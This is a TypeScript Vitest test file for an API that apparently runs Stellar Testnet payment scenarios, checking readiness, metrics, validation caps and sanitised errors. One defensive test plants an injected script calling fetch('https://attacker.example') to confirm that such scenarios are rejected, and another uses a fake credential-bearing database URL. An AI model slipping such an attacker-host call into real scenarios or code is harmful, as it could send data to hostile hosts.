import { afterEach, describe, expect, it, vi } from "vitest";
import { buildApp } from "../src/app.js";
import { closeAfterDrain, type AppInstance } from "../src/app.js";
import type { LedgerExecution, LedgerExecutionOptions, LedgerGateway, Scenario } from "../src/domain.js";
import type { AppConfig } from "../src/config.js";
import { SafeRunError } from "../src/errors.js";
import { DatabaseTimeoutError, DatabaseUnavailableError } from "../src/database.js";
import { RunService, type RunLifecycleLog } from "../src/run-service.js";
import { InMemoryRunStore } from "../src/run-store.js";
import { createScenarioRegistry } from "../src/scenarios.js";
import { completeScenario } from "./fixtures.js";
import { CircuitBreaker } from "../src/circuit-breaker.js";
import { GatewayMetrics } from "../src/gateway-metrics.js";
import type { ReadinessCheck } from "../src/app.js";

const config: AppConfig = {
  host: "127.0.0.1",
  port: 3001,
  logLevel: "silent",
  horizonUrl: "https://horizon-testnet.stellar.org",
  friendbotUrl: "https://friendbot.stellar.org",
  runTimeoutMs: 5_000,
  stepTimeoutMs: 1_000,
  maxConcurrentRuns: 2,
  metricsEnabled: false,
  maxConcurrentFriendbotRequests: 5,
  maxStoredRuns: 100,
  runRetentionMs: 60_000,
  rateLimitMax: 100,
  runRateLimitMax: 50,
  rateLimitWindowMs: 60_000,
  bodyLimitBytes: 16_384,
  persistenceMode: "disabled",
  runPersistenceEnabled: false,
  databasePoolMax: 5,
  databaseConnectionTimeoutMs: 5_000,
  databaseQueryTimeoutMs: 5_000,
  databaseIdleTimeoutMs: 10_000,
};

const ledger: LedgerGateway = {
  execute: vi.fn(async (_scenario: Scenario): Promise<LedgerExecution> => ({
    steps: [{ id: "send-xlm", type: "payment", status: "passed", message: "Confirmed." }],
    assertions: [{ type: "balanceEquals", status: "passed", expected: "5", actual: "5", message: "Balance matched." }],
  })),
};

const apps: AppInstance[] = [];

function createApp(options: {
  config?: AppConfig;
  ledger?: LedgerGateway;
  clock?: () => number;
  runLogger?: { info(fields: RunLifecycleLog): void };
  readinessChecks?: { horizon?: ReadinessCheck; database?: ReadinessCheck };
  horizonCircuit?: CircuitBreaker;
  gatewayMetrics?: GatewayMetrics;
} = {}) {
  const app = buildApp({
    config: options.config ?? config,
    ledger: options.ledger ?? ledger,
    // Never hit the real Horizon from unit tests.
    readinessChecks: { horizon: async () => {}, ...options.readinessChecks },
    ...(options.horizonCircuit ? { horizonCircuit: options.horizonCircuit } : {}),
    ...(options.gatewayMetrics ? { gatewayMetrics: options.gatewayMetrics } : {}),
    ...(options.clock ? { clock: options.clock } : {}),
    ...(options.runLogger ? { runLogger: options.runLogger } : {}),
  });
  apps.push(app);
  return app;
}

afterEach(async () => {
  await Promise.all(apps.splice(0).map((app) => app.close()));
  vi.clearAllMocks();
});

describe("SoroLink API", () => {
  it("reports Testnet health", async () => {
    const response = await createApp().inject({ method: "GET", url: "/health" });
    expect(response.statusCode).toBe(200);
    expect(response.json()).toEqual({ status: "ok", network: "testnet" });
  });

  it("disables process metrics unless explicitly enabled", async () => {
    const response = await createApp().inject({ method: "GET", url: "/metrics" });
    expect(response.statusCode).toBe(404);
  });

  it("exposes only bounded aggregate metrics when enabled", async () => {
    const app = createApp({ config: { ...config, metricsEnabled: true } });
    const response = await app.inject({ method: "GET", url: "/metrics" });
    expect(response.statusCode).toBe(200);
    expect(response.headers["content-type"]).toContain("text/plain");
    expect(response.body).toContain('sorolink_terminal_runs_total{outcome="passed"} 0');
    expect(response.body).toContain('sorolink_rejected_run_starts_total{reason="capacity"} 0');
    expect(response.body).toContain("sorolink_run_duration_seconds_count 0");
    expect([...response.body.matchAll(/\{([^}]+)\}/g)].map((match) => match[1])).toEqual([
      'outcome="passed"',
      'outcome="failed"',
      'outcome="cancelled"',
      'reason="capacity"',
      'reason="draining"',
      'state="closed"',
      'state="open"',
      'state="half_open"',
      'operation="friendbot_funding"',
      'operation="friendbot_funding"',
      'operation="horizon_read"',
      'operation="horizon_read"',
      'operation="transaction_submission"',
      'operation="transaction_submission"',
    ]);
    expect(response.body).not.toContain("test-scenario");
    expect(response.body).not.toContain("account");
    expect(response.body).not.toContain("scenario=");
  });

  it("correlates structured run lifecycle logs with the request without logging its body", async () => {
    const events: RunLifecycleLog[] = [];
    const app = createApp({ runLogger: { info: (event) => events.push(event) } });
    const response = await app.inject({
      method: "POST",
      url: "/api/v1/runs",
      headers: { "request-id": "request-correlation-1" },
      payload: { scenarioId: "xlm-payment", inputs: {} },
    });
    const runId = response.json().id as string;
    await vi.waitFor(() => expect(events).toHaveLength(2));

    expect(events[0]).toMatchObject({
      event: "run.started",
      runId,
      scenarioId: "xlm-payment",
      scenarioVersion: "1.0.0",
      requestId: expect.any(String),
      status: "requested",
    });
    expect(events[1]).toMatchObject({
      event: "run.completed",
      runId,
      requestId: events[0]!.requestId,
      status: "passed",
    });
    expect(JSON.stringify(events)).not.toContain("inputs");
    expect(Object.keys(events[0]!).sort()).toEqual([
      "durationMs",
      "event",
      "requestId",
      "runId",
      "scenarioId",
      "scenarioVersion",
      "status",
    ]);
  });

  it("reports explicitly disabled persistence readiness on the unchanged P1 path", async () => {
    const response = await createApp().inject({ method: "GET", url: "/ready" });
    expect(response.statusCode).toBe(200);
    expect(response.json()).toEqual({
      status: "ready",
      network: "testnet",
      database: "disabled",
      services: { horizon: "ready", database: "disabled" },
      checks: {
        horizon: { status: "ready", elapsedMs: expect.any(Number) },
        database: { status: "disabled", elapsedMs: 0 },
      },
    });
  });

  // ── Issue #255: effective run-capacity limits in readiness ───────────────
  describe("readiness run capacity", () => {
    it("exposes configured and active run counts without internal configuration", async () => {
      const app = createApp({ config: { ...config, maxConcurrentRuns: 3, metricsEnabled: false } });
      const response = await app.inject({ method: "GET", url: "/ready" });

      expect(response.statusCode).toBe(200);
      const body = response.json();
      expect(body.capacity).toEqual({ configuredMaxConcurrentRuns: 3, activeRuns: 0 });
      expect(response.body).not.toContain("horizon-testnet.stellar.org");
      expect(response.body).not.toContain("friendbot");
      expect(response.body).not.toContain("databasePoolMax");
      expect(response.body).not.toContain("postgresql://");
    });

    it("tracks active runs as they start and finish", async () => {
      let release!: (value: LedgerExecution) => void;
      const blockedLedger: LedgerGateway = {
        execute: vi.fn(() => new Promise<LedgerExecution>((resolve) => { release = resolve; })),
      };
      const app = createApp({ config: { ...config, maxConcurrentRuns: 2 }, ledger: blockedLedger });

      const before = (await app.inject({ method: "GET", url: "/ready" })).json();
      expect(before.capacity).toEqual({ configuredMaxConcurrentRuns: 2, activeRuns: 0 });

      const started = await app.inject({ method: "POST", url: "/api/v1/runs", payload: { scenarioId: "xlm-payment" } });
      expect(started.statusCode).toBe(202);
      await vi.waitFor(() => expect(blockedLedger.execute).toHaveBeenCalled());

      const during = (await app.inject({ method: "GET", url: "/ready" })).json();
      expect(during.capacity).toEqual({ configuredMaxConcurrentRuns: 2, activeRuns: 1 });

      release({ steps: [], assertions: [] });
      const id = started.json().id as string;
      await vi.waitFor(async () => {
        expect((await app.inject({ method: "GET", url: `/api/v1/runs/${id}` })).json().status).toBe("passed");
      });

      const after = (await app.inject({ method: "GET", url: "/ready" })).json();
      expect(after.capacity).toEqual({ configuredMaxConcurrentRuns: 2, activeRuns: 0 });
    });

    it("reports capacity even when metrics are disabled", async () => {
      const app = createApp({ config: { ...config, metricsEnabled: false, maxConcurrentRuns: 4 } });
      expect((await app.inject({ method: "GET", url: "/metrics" })).statusCode).toBe(404);
      const response = await app.inject({ method: "GET", url: "/ready" });
      expect(response.statusCode).toBe(200);
      expect(response.json().capacity).toEqual({ configuredMaxConcurrentRuns: 4, activeRuns: 0 });
    });
  });

  // ── Issue #254: published-scenario catalogue fingerprint ─────────────────
  describe("published scenario catalogue fingerprint", () => {
    it("returns fingerprint and version metadata without scenario definitions", async () => {
      const response = await createApp().inject({ method: "GET", url: "/api/v1/scenarios/fingerprint" });
      expect(response.statusCode).toBe(200);
      const body = response.json();
      expect(body.fingerprint).toMatch(/^sha256:[a-f0-9]{64}$/);
      expect(body).toHaveProperty("catalogueVersion");
      expect(body).not.toHaveProperty("items");
      expect(body).not.toHaveProperty("scenarios");
      expect(response.body).not.toContain("assertions");
      expect(response.body).not.toContain("steps");
    });

    it("is stable across repeated calls and independent of ordering", async () => {
      const app = createApp();
      const first = (await app.inject({ method: "GET", url: "/api/v1/scenarios/fingerprint" })).json();
      const second = (await app.inject({ method: "GET", url: "/api/v1/scenarios/fingerprint" })).json();
      expect(second.fingerprint).toBe(first.fingerprint);
      expect(second.catalogueVersion).toBe(first.catalogueVersion);
    });

    it("changes the fingerprint when a scenario definition changes", async () => {
      const base = (await createApp().inject({ method: "GET", url: "/api/v1/scenarios/fingerprint" })).json();
      const modified = completeScenario();
      modified.description = `${modified.description} (changed)`;
      const app = createApp({ config: { ...config, inlineScenarios: [modified] } });
      const changed = (await app.inject({ method: "GET", url: "/api/v1/scenarios/fingerprint" })).json();
      expect(changed.fingerprint).not.toBe(base.fingerprint);
    });
  });

  // ── Issue #252: optimistic-concurrency conflicts during finalization ─────
  describe("run finalization conflicts", () => {
    it("returns the defined conflict response and preserves the newest persisted evidence", async () => {
      const store = new InMemoryRunStore();
      const originalUpdate = store.update.bind(store);
      let conflictInjected = false;
      store.update = async (run) => {
        if (!conflictInjected && run.status === "passed") {
          conflictInjected = true;
          // Simulate a competing writer that persisted newer evidence first.
          const current = await store.get(run.id);
          if (current) {
            await originalUpdate({
              ...current,
              steps: [{ id: "competing-writer", type: "payment", status: "passed", message: "Newer evidence." }],
            });
          }
        }
        return originalUpdate(run);
      };

      const runs = new RunService(store, ledger, {
        maxConcurrentRuns: 2,
        runTimeoutMs: 5_000,
        stepTimeoutMs: 1_000,
      });
      const scenario = createScenarioRegistry().find("xlm-payment")!;
      const run = await runs.start(scenario);

      await vi.waitFor(async () => {
        const persisted = await runs.get(run.id);
        expect(persisted.status).toBe("passed");
      });

      const persisted = await runs.get(run.id);
      expect(persisted.steps.map((step) => step.id)).toContain("competing-writer");
      expect(conflictInjected).toBe(true);
    });
  });

  describe("readiness checks", () => {
    it("probes Horizon /fee_stats by default and reports it ready", async () => {
      const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("{}", { status: 200 }));
      try {
        const app = buildApp({ config, ledger });
        apps.push(app);
        const response = await app.inject({ method: "GET", url: "/ready" });

        expect(response.statusCode).toBe(200);
        expect(String(fetchMock.mock.calls[0]![0])).toBe("https://horizon-testnet.stellar.org/fee_stats");
        expect(response.json().services).toEqual({ horizon: "ready", database: "disabled" });
      } finally {
        fetchMock.mockRestore();
      }
    });

    it("returns 503 when the Horizon probe responds with an error status", async () => {
      const fetchMock = vi.spyOn(globalThis, "fetch").mockResolvedValue(new Response("", { status: 503 }));
      try {
        const app = buildApp({ config, ledger });
        apps.push(app);
        const response = await app.inject({ method: "GET", url: "/ready" });

        expect(response.statusCode).toBe(503);
        expect(response.json().services.horizon).toBe("unavailable");
      } finally {
        fetchMock.mockRestore();
      }
    });

    it("returns 503 with individual statuses when Horizon is unreachable", async () => {
      const app = createApp({ readinessChecks: { horizon: async () => { throw new Error("ECONNREFUSED"); } } });
      const response = await app.inject({ method: "GET", url: "/ready" });

      expect(response.statusCode).toBe(503);
      expect(response.json()).toEqual({
        status: "unavailable",
        network: "testnet",
        database: "disabled",
        services: { horizon: "unavailable", database: "disabled" },
        checks: {
          horizon: { status: "unavailable", elapsedMs: expect.any(Number) },
          database: { status: "disabled", elapsedMs: 0 },
        },
      });
    });

    it("returns 503 when a Horizon probe exceeds the readiness timeout", async () => {
      const app = createApp({
        config: { ...config, readinessTimeoutMs: 20 },
        readinessChecks: { horizon: () => new Promise(() => {}) },
      });
      const response = await app.inject({ method: "GET", url: "/ready" });

      expect(response.statusCode).toBe(503);
      expect(response.json().services.horizon).toBe("unavailable");
    });

    it("runs the database probe in persistence mode and reports it ready", async () => {
      const selectOne = vi.fn(async () => {});
      const app = createApp({ readinessChecks: { database: selectOne } });
      const response = await app.inject({ method: "GET", url: "/ready" });

      expect(response.statusCode).toBe(200);
      expect(selectOne).toHaveBeenCalledOnce();
      expect(response.json()).toMatchObject({ status: "ready", database: "ready", services: { horizon: "ready", database: "ready" } });
    });

    it("returns 503 when the database cannot accept queries", async () => {
      const app = createApp({ readinessChecks: { database: async () => { throw new DatabaseUnavailableError(); } } });
      const response = await app.inject({ method: "GET", url: "/ready" });

      expect(response.statusCode).toBe(503);
      expect(response.json()).toMatchObject({ status: "unavailable", services: { horizon: "ready", database: "unavailable" } });
    });

    it("reports the elapsed time of healthy checks", async () => {
      let now = 1_000;
      const app = createApp({
        clock: () => now,
        readinessChecks: { horizon: async () => { now += 12; }, database: async () => {} },
      });
      const response = await app.inject({ method: "GET", url: "/ready" });

      expect(response.statusCode).toBe(200);
      expect(response.json().checks).toEqual({
        horizon: { status: "ready", elapsedMs: 12 },
        database: { status: "ready", elapsedMs: 0 },
      });
    });

    it("reports a timed-out check with its elapsed time capped at the timeout", async () => {
      let now = 1_000;
      const app = createApp({
        config: { ...config, readinessTimeoutMs: 20 },
        clock: () => now,
        readinessChecks: {
          horizon: () => { now += 500; return new Promise(() => {}); },
          database: async () => { throw new DatabaseTimeoutError(); },
        },
      });
      const response = await app.inject({ method: "GET", url: "/ready" });

      expect(response.statusCode).toBe(503);
      expect(response.json()).toMatchObject({
        services: { horizon: "unavailable", database: "unavailable" },
        checks: { horizon: { status: "timeout", elapsedMs: 20 }, database: { status: "timeout", elapsedMs: 0 } },
      });
    });

    it("never exposes raw dependency errors", async () => {
      const app = createApp({
        readinessChecks: { database: async () => { throw new Error("connect failed: postgres://admin:hunter2@db.internal/sorolink"); } },
      });
      const response = await app.inject({ method: "GET", url: "/ready" });

      expect(response.statusCode).toBe(503);
      expect(response.json().checks.database).toEqual({ status: "unavailable", elapsedMs: expect.any(Number) });
      expect(response.body).not.toMatch(/postgres|hunter2|db\.internal|connect failed/);
    });

    it("keeps /health a dependency-free liveness check", async () => {
      const horizon = vi.fn(async () => { throw new Error("down"); });
      const database = vi.fn(async () => { throw new Error("down"); });
      const app = createApp({ readinessChecks: { horizon, database } });
      const response = await app.inject({ method: "GET", url: "/health" });

      expect(response.statusCode).toBe(200);
      expect(response.json()).toEqual({ status: "ok", network: "testnet" });
      expect(horizon).not.toHaveBeenCalled();
      expect(database).not.toHaveBeenCalled();
    });
  });

  it("exposes the Horizon circuit state in /metrics", async () => {
    let now = 0;
    const breaker = new CircuitBreaker("Horizon", { now: () => now });
    const app = createApp({ config: { ...config, metricsEnabled: true }, horizonCircuit: breaker });
    for (let i = 0; i < 5; i += 1) await breaker.execute(() => Promise.reject(new Error("down"))).catch(() => {});

    let body = (await app.inject({ method: "GET", url: "/metrics" })).body;
    expect(body).toContain('sorolink_horizon_circuit_state{state="open"} 1');
    expect(body).toContain('sorolink_horizon_circuit_state{state="closed"} 0');
    expect(body).toContain("sorolink_horizon_circuit_opens_total 1");

    now += 30_000;
    body = (await app.inject({ method: "GET", url: "/metrics" })).body;
    expect(body).toContain('sorolink_horizon_circuit_state{state="half_open"} 1');
  });

  it("exposes aggregate gateway timings in /metrics", async () => {
    let now = 0;
    const gatewayMetrics = new GatewayMetrics(() => now);
    const app = createApp({ config: { ...config, metricsEnabled: true }, gatewayMetrics });
    await gatewayMetrics.measure("horizon_read", async () => { now += 250; });
    await gatewayMetrics.measure("horizon_read", async () => { now += 500; throw new Error("down"); }).catch(() => {});

    const { body } = await app.inject({ method: "GET", url: "/metrics" });

    expect(body).toContain('sorolink_gateway_operation_duration_seconds_sum{operation="horizon_read"} 0.75');
    expect(body).toContain('sorolink_gateway_operation_duration_seconds_count{operation="horizon_read"} 2');
    expect(body).toContain('sorolink_gateway_operation_duration_seconds_count{operation="transaction_submission"} 0');
  });

  it("fails closed for version history when published persistence is disabled", async () => {
    const response = await createApp().inject({ method: "GET", url: "/api/v1/scenarios/xlm-payment/versions" });
    expect(response.statusCode).toBe(503);
    expect(response.json().error.code).toBe("PERSISTENCE_REQUIRED");
  });

  it("lists the bundled scenarios", async () => {
    const response = await createApp().inject({ method: "GET", url: "/api/v1/scenarios" });
    expect(response.statusCode).toBe(200);
    expect(response.json().items.length).toBeGreaterThanOrEqual(10);
    expect(response.json().items[0].contentHash).toMatch(/^sha256:[a-f0-9]{64}$/);
  });

  it.each(["json", "csv"])("returns 501 for run export in %s format without persistence", async (format) => {
    const response = await createApp().inject({
      method: "GET",
      url: `/api/v1/runs/export?format=${format}`,
    });
    expect(response.statusCode).toBe(501);
    expect(response.json().error.code).toBe("PERSISTENCE_REQUIRED");
  });

  it("publishes an OpenAPI 3.1 document containing declarative endpoints", async () => {
    const response = await createApp().inject({ method: "GET", url: "/openapi.json" });
    expect(response.statusCode).toBe(200);
    expect(response.json()).toMatchObject({ openapi: "3.1.0" });
    expect(response.json().paths).toHaveProperty("/api/v1/runs/definitions");
    expect(response.json().paths).toHaveProperty("/api/v1/runs/export");
    expect(response.json().paths).toHaveProperty("/api/v1/scenarios/{scenarioId}/versions");
    expect(response.json().paths).toHaveProperty("/api/v1/scenarios/{scenarioId}/versions/{version}/export");
    expect(response.json().paths).toHaveProperty("/api/v1/scenarios/fingerprint");
    expect(response.json().components.schemas).toHaveProperty("ScenarioV1");
  });

  it.each(["POST", "PUT", "PATCH", "DELETE"] as const)("does not expose public scenario mutation via %s", async (method) => {
    const response = await createApp().inject({ method, url: "/api/v1/scenarios/xlm-payment/versions", payload: { name: "attacker change" } });
    expect(response.statusCode).toBe(404);
  });

  it("validates and starts an inline JSON scenario with version and content hash", async () => {
    const app = createApp();
    const definition = completeScenario();
    const validated = await app.inject({ method: "POST", url: "/api/v1/scenarios/validate", payload: definition });
    expect(validated.statusCode).toBe(200);
    expect(validated.json()).toMatchObject({ valid: true, scenarioId: definition.id, schemaVersion: 1 });
    expect(validated.json().contentHash).toMatch(/^sha256:[a-f0-9]{64}$/);

    const started = await app.inject({ method: "POST", url: "/api/v1/runs/definitions", payload: definition });
    expect(started.statusCode).toBe(202);
    expect(started.json()).toMatchObject({ scenarioId: definition.id, scenarioVersion: "1.0.0", scenarioSchemaVersion: 1 });
    expect(started.json().scenarioContentHash).toBe(validated.json().contentHash);
  });

  it("performs semantic dry-run validation without calling Testnet", async () => {
    const execute = vi.fn(async (_scenario: Scenario): Promise<LedgerExecution> => ({
      steps: [],
      assertions: [],
    }));
    const app = createApp({ ledger: { execute } });
    const definition = completeScenario();
    definition.accounts = [{ id: "sender", generate: true, fund: true }];
    definition.steps = [{
      id: "pay",
      type: "payment",
      from: "missing-sender",
      to: "missing-recipient",
      asset: "xlm",
      amount: "1",
    }];
    definition.assertions = [{ type: "accountExists", account: "missing-account" }];

    const response = await app.inject({
      method: "POST",
      url: "/api/v1/scenarios/validate?dryRun=true",
      payload: definition,
    });

    expect(response.statusCode).toBe(400);
    expect(response.json().valid).toBe(false);
    expect(response.json().errors).toBeInstanceOf(Array);
    expect(response.json().errors.length).toBeGreaterThan(0);
    expect(response.json().error.details.length).toBeGreaterThan(0);
    expect(execute).not.toHaveBeenCalled();
  });

  it("treats dryRun=true as a full local validation and schema-only validation as semantic-free", async () => {
    const execute = vi.fn(async (_scenario: Scenario): Promise<LedgerExecution> => ({
      steps: [],
      assertions: [],
    }));
    const app = createApp({ ledger: { execute } });
    const definition = completeScenario();
    definition.accounts = [{ id: "issuer", generate: true, fund: true }];

    const schemaOnly = await app.inject({
      method: "POST",
      url: "/api/v1/scenarios/validate",
      payload: definition,
    });
    expect(schemaOnly.statusCode).toBe(200);

    const dryRun = await app.inject({
      method: "POST",
      url: "/api/v1/scenarios/validate?dryRun=true",
      payload: definition,
    });
    expect(dryRun.statusCode).toBe(400);
    expect(dryRun.json().valid).toBe(false);
    expect(dryRun.json().errors.length).toBeGreaterThan(0);
    expect(execute).not.toHaveBeenCalled();
  });

  it("validates and starts a raw YAML scenario", async () => {
    const yaml = `schemaVersion: 1\nid: api-yaml\nversion: 1\nname: API YAML\ndescription: Submitted as YAML.\nnetwork: testnet\naccounts:\n  - { id: sender, generate: true, fund: true }\n  - { id: recipient, generate: true, fund: true }\nassets:\n  - { id: xlm, type: native }\nsteps:\n  - { id: pay, type: payment, from: sender, to: recipient, asset: xlm, amount: \"1\" }\nassertions:\n  - { type: stepSucceeded, step: pay }\n`;
    const app = createApp();
    expect((await app.inject({ method: "POST", url: "/api/v1/scenarios/validate", headers: { "content-type": "application/yaml" }, payload: yaml })).statusCode).toBe(200);
    expect((await app.inject({ method: "POST", url: "/api/v1/runs/definitions", headers: { "content-type": "application/yaml" }, payload: yaml })).statusCode).toBe(202);
  });

  it.each([
    ["truncated JSON", "/api/v1/scenarios/validate", '{"private-marker":', "INVALID_SCENARIO", "Scenario definition is invalid.", "definition is not valid JSON"],
    ["invalid JSON", "/api/v1/scenarios/validate", "{private-marker}", "INVALID_SCENARIO", "Scenario definition is invalid.", "definition is not valid JSON"],
    ["truncated JSON", "/api/v1/runs/definitions", '{"private-marker":', "INVALID_SCENARIO", "Scenario definition is invalid.", "definition is not valid JSON"],
    ["invalid JSON", "/api/v1/runs/definitions", "{private-marker}", "INVALID_SCENARIO", "Scenario definition is invalid.", "definition is not valid JSON"],
    ["truncated JSON", "/api/v1/runs", '{"private-marker":', "INVALID_REQUEST", "The request body is invalid.", "request body is not valid JSON"],
    ["invalid JSON", "/api/v1/runs", "{private-marker}", "INVALID_REQUEST", "The request body is invalid.", "request body is not valid JSON"],
  ])("rejects %s on %s without exposing parser internals", async (_label, url, payload, code, message, detail) => {
    const response = await createApp().inject({
      method: "POST",
      url,
      headers: { "content-type": "application/json" },
      payload,
    });
    expect(response.statusCode).toBe(400);
    expect(response.json().error).toMatchObject({
      code,
      message,
      details: [detail],
    });
    expect(response.body).not.toContain("private-marker");
    expect(response.body).not.toContain("SyntaxError");
    expect(response.body).not.toContain("FST_ERR_CTP_INVALID_JSON_BODY");
    expect(response.body).not.toContain("Body is not valid JSON");
  });

  it.each([
    "/api/v1/scenarios/validate",
    "/api/v1/runs/definitions",
  ])("rejects malformed YAML on %s as a sanitized scenario parser error", async (url) => {
    const response = await createApp().inject({
      method: "POST",
      url,
      headers: { "content-type": "application/yaml" },
      payload: "accounts: [\n",
    });
    expect(response.statusCode).toBe(400);
    expect(response.json().error).toMatchObject({
      code: "INVALID_SCENARIO",
      message: "Scenario definition is invalid.",
      details: ["definition is not valid YAML"],
    });
    expect(response.body).not.toContain("YAMLParseError");
  });

  it("keeps genuine unexpected server failures on the sanitized 500 path", async () => {
    const app = createApp();
    app.get("/test-only-internal-failure", async () => { throw new Error("private implementation detail"); });
    const response = await app.inject({ method: "GET", url: "/test-only-internal-failure" });
    expect(response.statusCode).toBe(500);
    expect(response.json().error).toMatchObject({ code: "INTERNAL_ERROR", message: "The request could not be completed." });
    expect(response.body).not.toContain("private implementation detail");
  });

  it("returns a sanitized 503 for genuine database availability failures", async () => {
    const app = createApp();
    app.get("/test-only-database-failure", async () => { throw new DatabaseUnavailableError(); });
    const response = await app.inject({ method: "GET", url: "/test-only-database-failure" });
    expect(response.statusCode).toBe(503);
    expect(response.json().error).toMatchObject({ code: "DATABASE_UNAVAILABLE", message: "The persistent scenario catalogue is temporarily unavailable." });
    expect(response.body).not.toContain("ECONNREFUSED");
    expect(response.body).not.toContain("postgresql://");
  });

  it("returns bounded validation details for malicious inline scenarios", async () => {
    const definition = completeScenario() as any;
    definition.network = "mainnet";
    definition.steps[0].script = "fetch('https://attacker.example')";
    const response = await createApp().inject({ method: "POST", url: "/api/v1/runs/definitions", payload: definition });
    expect(response.statusCode).toBe(400);
    expect(response.json().error).toMatchObject({ code: "INVALID_SCENARIO", message: "Scenario definition is invalid." });
    expect(response.json().error.details.length).toBeLessThanOrEqual(50);
    expect(response.body).not.toContain("process.env");
  });

  // ── Issue #256: capped validation error details ──────────────────────────
  describe("validation error detail caps", () => {
    it("caps validation issues for a maximum-size invalid scenario and reports truncation", async () => {
      const definition = completeScenario() as any;
      // Produce far more than the documented maximum number of validation issues.
      definition.accounts = Array.from({ length: 200 }, (_, index) => ({
        id: `account-${index}`,
        generate: "not-a-boolean",
        fund: "not-a-boolean",
      }));
      definition.steps = Array.from({ length: 200 }, (_, index) => ({
        id: `step-${index}`,
        type: "payment",
        from: "missing",
        to: "missing",
        asset: "xlm",
        amount: "not-a-number",
      }));
      definition.assertions = Array.from({ length: 200 }, () => ({ type: "unknownAssertion" }));

      const response = await createApp({ config: { ...config, bodyLimitBytes: 256_000 } }).inject({
        method: "POST",
        url: "/api/v1/scenarios/validate",
        payload: definition,
      });

      expect(response.statusCode).toBe(400);
      const body = response.json();
      expect(body.valid).toBe(false);
      expect(body.errors).toBeInstanceOf(Array);
      expect(body.errors.length).toBeLessThanOrEqual(50);
      expect(body.error).toMatchObject({ code: "INVALID_SCENARIO", message: "Scenario definition is invalid." });
      expect(body.error.details.length).toBeLessThanOrEqual(50);
      expect(body.truncated).toBe(true);
      expect(body.error.truncated).toBe(true);
      for (const issue of body.errors) {
        expect(issue.path.length).toBeLessThanOrEqual(256);
        expect(issue.message.length).toBeLessThanOrEqual(256);
      }
    });

    it("does not report truncation for a small invalid scenario", async () => {
      const definition = completeScenario() as any;
      definition.network = "mainnet";
      const response = await createApp().inject({ method: "POST", url: "/api/v1/scenarios/validate", payload: definition });
      expect(response.statusCode).toBe(400);
      expect(response.json().truncated).toBe(false);
      expect(response.json().error.truncated).toBe(false);
    });
  });

  // ── Issue #257: bulk validation endpoint ─────────────────────────────────
  describe("bulk scenario validation", () => {
    it("validates multiple JSON and YAML definitions without executing them", async () => {
      const execute = vi.fn(async (_scenario: Scenario): Promise<LedgerExecution> => ({ steps: [], assertions: [] }));
      const app = createApp({ ledger: { execute } });
      const valid = completeScenario();
      const invalid = { ...completeScenario(), network: "mainnet" };
      const yaml = `schemaVersion: 1\nid: bulk-yaml\nversion: 1\nname: Bulk YAML\ndescription: Submitted as YAML.\nnetwork: testnet\naccounts:\n  - { id: sender, generate: true, fund: true }\n  - { id: recipient, generate: true, fund: true }\nassets:\n  - { id: xlm, type: native }\nsteps:\n  - { id: pay, type: payment, from: sender, to: recipient, asset: xlm, amount: \"1\" }\nassertions:\n  - { type: stepSucceeded, step: pay }\n`;

      const response = await app.inject({
        method: "POST",
        url: "/api/v1/scenarios/validate/bulk",
        payload: {
          definitions: [
            { format: "json", definition: valid },
            { format: "json", definition: invalid },
            { format: "yaml", definition: yaml },
          ],
        },
      });

      expect(response.statusCode).toBe(200);
      const body = response.json();
      expect(body.results).toHaveLength(3);
      expect(body.results.map((result: { index: number }) => result.index)).toEqual([0, 1, 2]);
      expect(body.results[0]).toMatchObject({ index: 0, valid: true, scenarioId: valid.id });
      expect(body.results[1]).toMatchObject({ index: 1, valid: false });
      expect(body.results[1].errors.length).toBeGreaterThan(0);
      expect(body.results[2]).toMatchObject({ index: 2, valid: true, scenarioId: "bulk-yaml" });
      expect(execute).not.toHaveBeenCalled();
    });

    it("enforces the maximum batch size", async () => {
      const execute = vi.fn(async (_scenario: Scenario): Promise<LedgerExecution> => ({ steps: [], assertions: [] }));
      const app = createApp({ ledger: { execute } });
      const definitions = Array.from({ length: 51 }, () => ({ format: "json", definition: completeScenario() }));
      const response = await app.inject({
        method: "POST",
        url: "/api/v1/scenarios/validate/bulk",
        payload: { definitions },
      });
      expect(response.statusCode).toBe(400);
      expect(response.json().error.code).toBe("INVALID_REQUEST");
      expect(execute).not.toHaveBeenCalled();
    });
  });

  // ── Issue #258: unsupported content encodings ────────────────────────────
  describe("content encoding handling", () => {
    it.each(["gzip", "br", "deflate", "zstd", "unknown-encoding"])(
      "returns 415 for unsupported content-encoding %s",
      async (encoding) => {
        const response = await createApp().inject({
          method: "POST",
          url: "/api/v1/scenarios/validate",
          headers: { "content-type": "application/json", "content-encoding": encoding },
          payload: completeScenario(),
        });
        expect(response.statusCode).toBe(415);
        expect(response.json().error).toMatchObject({ code: "UNSUPPORTED_MEDIA_TYPE" });
        expect(response.json().error.requestId).toBeTruthy();
      },
    );

    it("returns 415 for a malformed content-encoding value", async () => {
      const response = await createApp().inject({
        method: "POST",
        url: "/api/v1/scenarios/validate",
        headers: { "content-type": "application/json", "content-encoding": "gzip, , br" },
        payload: completeScenario(),
      });
      expect(response.statusCode).toBe(415);
      expect(response.json().error.code).toBe("UNSUPPORTED_MEDIA_TYPE");
    });

    it("still accepts identity-encoded JSON and YAML bodies", async () => {
      const app = createApp();
      const jsonResponse = await app.inject({
        method: "POST",
        url: "/api/v1/scenarios/validate",
        headers: { "content-type": "application/json", "content-encoding": "identity" },
        payload: completeScenario(),
      });
      expect(jsonResponse.statusCode).toBe(200);

      const yaml = `schemaVersion: 1\nid: api-yaml-identity\nversion: 1\nname: API YAML\ndescription: Submitted as YAML.\nnetwork: testnet\naccounts:\n  - { id: sender, generate: true, fund: true }\n  - { id: recipient, generate: true, fund: true }\nassets:\n  - { id: xlm, type: native }\nsteps:\n  - { id: pay, type: payment, from: sender, to: recipient, asset: xlm, amount: \"1\" }\nassertions:\n  - { type: stepSucceeded, step: pay }\n`;
      const yamlResponse = await app.inject({
        method: "POST",
        url: "/api/v1/scenarios/validate",
        headers: { "content-type": "application/yaml", "content-encoding": "identity" },
        payload: yaml,
      });
      expect(yamlResponse.statusCode).toBe(200);
    });
  });

  it("returns a consistent not-found envelope", async () => {
    const response = await createApp().inject({ method: "GET", url: "/api/v1/scenarios/unknown" });
    expect(response.statusCode).toBe(404);
    expect(response.json().error.code).toBe("SCENARIO_NOT_FOUND");
  });

  it("rejects unknown request properties", async () => {
    const response = await createApp().inject({
      method: "POST",
      url: "/api/v1/runs",
      payload: { scenarioId: "xlm-payment", network: "mainnet" },
    });
    expect(response.statusCode).toBe(400);
    expect(response.json().error.code).toBe("INVALID_REQUEST");
  });

